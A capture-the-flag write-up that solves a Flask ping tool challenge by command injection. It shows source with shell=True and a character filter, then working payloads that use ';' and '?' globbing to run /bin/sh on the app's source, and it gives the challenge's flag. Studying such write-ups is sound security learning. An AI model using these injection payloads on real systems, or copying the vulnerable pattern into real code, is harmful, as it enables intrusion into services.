# Duck Nettool Revenge Write-up

## Challenge

We are given a small Flask web application named **Duck Nettool Revenge**. The web page provides a simple “Run ping” feature. The challenge description says:

> Solve on local first because on remote have captcha.
> On remote it will replace all `v1t{fake_flag}` with real flag.
> Flag on the source code.

This hint is very important: the flag is not necessarily inside `flag.txt`; it may appear somewhere in the application source after the remote replacement.

## Source Review

The interesting part of `app.py` is the request handler:

```python
target = request.form.get("target", "")

if not ALLOWED_TARGET_RE.fullmatch(target):
    output = "Only host-like characters are allowed"

command = f"ping -c 1 {target}"
output = subprocess.check_output(
    command,
    shell=True,
    stderr=subprocess.STDOUT,
    timeout=5,
    text=True,
    env={"PATH": "/bin:/usr/bin"},
)
```

The application builds a shell command using user input:

```bash
ping -c 1 <target>
```

and executes it with:

```python
shell=True
```

This is command injection.

The filter looks restrictive at first:

```python
ALLOWED_TARGET_RE = re.compile(r"^(?!.* \.)(?!.*\. )[i0-9.;?/ ]+$")
```

Allowed characters include:

```text
i 0-9 . ; ? / space
```

The most important allowed character is `;`, which allows us to terminate the `ping` command and run another shell command.

However, letters such as `c`, `a`, `t`, `s`, `h`, etc. are not allowed directly. To bypass this, we can use shell globbing with `?`.

In POSIX shell, `?` matches exactly one character in a path. For example:

```text
/?i?/??  -> /bin/sh
/???/???.?? -> /app/app.py
```

So we can execute:

```bash
/bin/sh /app/app.py
```

without typing forbidden characters.

## Failed Attempts

First, I tried running `flag.py`:

```text
0; /???/?????/???/??????3 /???/????.??
```

This runs approximately:

```bash
/usr/local/bin/python3 /app/flag.py
```

But the output was only:

```text
FLAG
```

This happens because `flag.py` only prints the literal string `FLAG`, so this is a decoy.

Next, I tried running `flag.txt` with Python:

```text
0; /???/?????/???/??????3 /???/????.???
```

This would run:

```bash
python3 /app/flag.txt
```

The idea was to trigger a Python `SyntaxError` and leak the flag line. However, the server returned:

```text
/usr/local/bin/python3: can't open file '/app/flag.txt': [Errno 13] Permission denied
```

So `flag.txt` is not readable by the web process.

## Intended Leak

The challenge description says the flag is on the source code and that remote replaces all occurrences of:

```text
v1t{fake_flag}
```

with the real flag.

Looking back at `app.py`, there is a large triple-quoted TODO comment at the top:

```python
"""
TODO / Deployment fixes

- The challenge is currently not solvable because:
  - flag.txt has incorrect permissions.
  - flag.py should print(FLAG) not 'FLAG'.

- Fix the deployment files before expecting a valid solve path.

- The SHA-256 hash of v1t{fake_flag} is not realistically brute-forceable,
  so the init Bash script also needs to be fixed.
"""
```

On remote, this fake flag is replaced with the real flag.

The problem is that we cannot simply use `cat /app/app.py`, because `cat` contains forbidden letters. Instead, we can make `/bin/sh` interpret the Python file as a shell script:

```bash
/bin/sh /app/app.py
```

When `sh` tries to execute the Python source, it fails and prints the triple-quoted TODO block as an error. Since stderr is redirected into stdout by the Flask app, the error appears in the web response.

## Final Payload

The final payload is:

```text
0; /?i?/?? /???/???.??
```

Expansion:

```text
0                    -> ping target
;                    -> terminate ping command
/?i?/??              -> /bin/sh
/???/???.??          -> /app/app.py
```

So the shell effectively runs:

```bash
ping -c 1 0; /bin/sh /app/app.py
```

## Output

The server response contains:

```text
/app/app.py: 12: 
TODO / Deployment fixes

- The challenge is currently not solvable because:
  - flag.txt has incorrect permissions.
  - flag.py should print(FLAG) not 'FLAG'.

- Fix the deployment files before expecting a valid solve path.

- The SHA-256 hash of v1t{br0_th15_15_duck} is not realistically brute-forceable,
  so the init Bash script also needs to be fixed.
: not found
```

Therefore the flag is:

```text
v1t{br0_th15_15_duck}
```

## Flag

```text
v1t{br0_th15_15_duck}
```
